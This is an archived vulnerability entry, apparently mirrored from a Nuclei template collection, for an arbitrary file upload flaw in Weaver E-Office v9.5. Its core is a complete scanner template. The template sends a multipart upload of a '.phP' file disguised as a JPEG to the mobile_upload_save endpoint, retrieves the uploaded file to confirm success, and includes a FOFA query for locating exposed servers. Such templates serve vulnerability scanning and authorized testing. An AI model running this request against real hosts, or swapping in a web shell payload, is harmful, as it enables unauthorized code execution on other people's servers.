---
title: 'weaver-eoffice-file-upload: Weaver E-Office v9.5 - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: Weaver E-Office
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/eoffice/weaver-eoffice-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/mXwtTtwxa4lg4S_p1P5X2sEVqBTCXNkoNC1asjNeim1LMmGRfmmdqVEgnrmh5T5zx18YdZ1HtRYTqY1RQpFbmLeB1qU1U1ruLagjtpSGg6rqPLyPOA
references:
- https://github.com/advisories/GHSA-w8g9-xrv8-vfw2
- https://pentest-tools.com/vulnerabilities-exploits/weaver-e-office-95-remote-code-execution_3156
- https://vuldb.com/vuln/228777
- https://nvd.nist.gov/vuln/detail/CVE-2023-2648
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/eoffice/weaver-eoffice-file-upload.yaml
- https://fortiguard.fortinet.com/encyclopedia/ips/56103
- https://github.com/sunyixuan1228/cve/blob/main/weaver.md
- https://nvd.nist.gov/vuln/detail/CVE-2023-34798
- https://cvefeed.io/vuln/detail/CVE-2023-2523
- https://vulners.com/nuclei/NUCLEI:CVE-2023-2648
---

# weaver-eoffice-file-upload: Weaver E-Office v9.5 - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mXwtTtwxa4lg4S_p1P5X2sEVqBTCXNkoNC1asjNeim1LMmGRfmmdqVEgnrmh5T5zx18YdZ1HtRYTqY1RQpFbmLeB1qU1U1ruLagjtpSGg6rqPLyPOA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Weaver E-Office
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Weaver E-Office version 9.5 is susceptible to an arbitrary file upload vulnerability. This flaw allows malicious actors to upload and execute arbitrary code or files without proper validation or authorization.

## PoC

```yaml
id: weaver-eoffice-file-upload

info:
  name: Weaver E-Office v9.5 - Arbitrary File Upload
  author: princechaddha
  severity: high
  description: |
    Weaver E-Office version 9.5 is susceptible to an arbitrary file upload vulnerability. This flaw allows malicious actors to upload and execute arbitrary code or files without proper validation or authorization.
  reference:
    - https://github.com/RCEraser/cve/blob/main/Weaver.md
  classification:
    cpe: cpe:2.3:a:weaver:e-office:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="泛微-EOffice"
    product: e-office
    vendor: weaver
  tags: e-office,weaver,intrusive,file-upload,vuln

variables:
  filename: '{{rand_base(7, "abc")}}'

http:
  - raw:
      - |
        POST /E-mobile/App/Ajax/ajax.php?action=mobile_upload_save  HTTP/1.1
        Host: {{Hostname}}
        Origin: {{BaseURL}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundarydRVCGWq4Cx3Sq6tt

        ------WebKitFormBoundarydRVCGWq4Cx3Sq6tt
        Content-Disposition: form-data; name="upload_quwan"; filename="{{filename}}.phP"
        Content-Type: image/jpeg

        {{randstr}}
        ------WebKitFormBoundarydRVCGWq4Cx3Sq6tt
        Content-Disposition: form-data; name="file"; filename=""
        Content-Type: application/octet-stream


        ------WebKitFormBoundarydRVCGWq4Cx3Sq6tt--
      - |
        GET /attachment/{{id}}/{{filename}}.phP HTTP/1.1
        Host: {{Hostname}}

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - '{{randstr}}'

    extractors:
      - type: regex
        name: id
        part: body
        group: 1
        internal: true
        regex:
          - '\\\/attachment\\\/([0-9]+)\\\/'
# digest: 4b0a004830460221009ef29219119184c6625f5671a9a1a3cfddbae46c889340cdb23c1253a8f9424d022100846173b877cf0249757434a6d96bf07d2f6b366226babf4f8402ee84e682b4a3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-eoffice-file-upload-weaver-e-office-v9-5-arbitrary-file-upload.yaml`](../../pocs/2025/2025_weaver-eoffice-file-upload-weaver-e-office-v9-5-arbitrary-file-upload.yaml)


## 参考链接

- https://github.com/advisories/GHSA-w8g9-xrv8-vfw2
- https://pentest-tools.com/vulnerabilities-exploits/weaver-e-office-95-remote-code-execution_3156
- https://vuldb.com/vuln/228777
- https://nvd.nist.gov/vuln/detail/CVE-2023-2648
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/eoffice/weaver-eoffice-file-upload.yaml
- https://fortiguard.fortinet.com/encyclopedia/ips/56103
- https://github.com/sunyixuan1228/cve/blob/main/weaver.md
- https://nvd.nist.gov/vuln/detail/CVE-2023-34798
- https://cvefeed.io/vuln/detail/CVE-2023-2523
- https://vulners.com/nuclei/NUCLEI:CVE-2023-2648
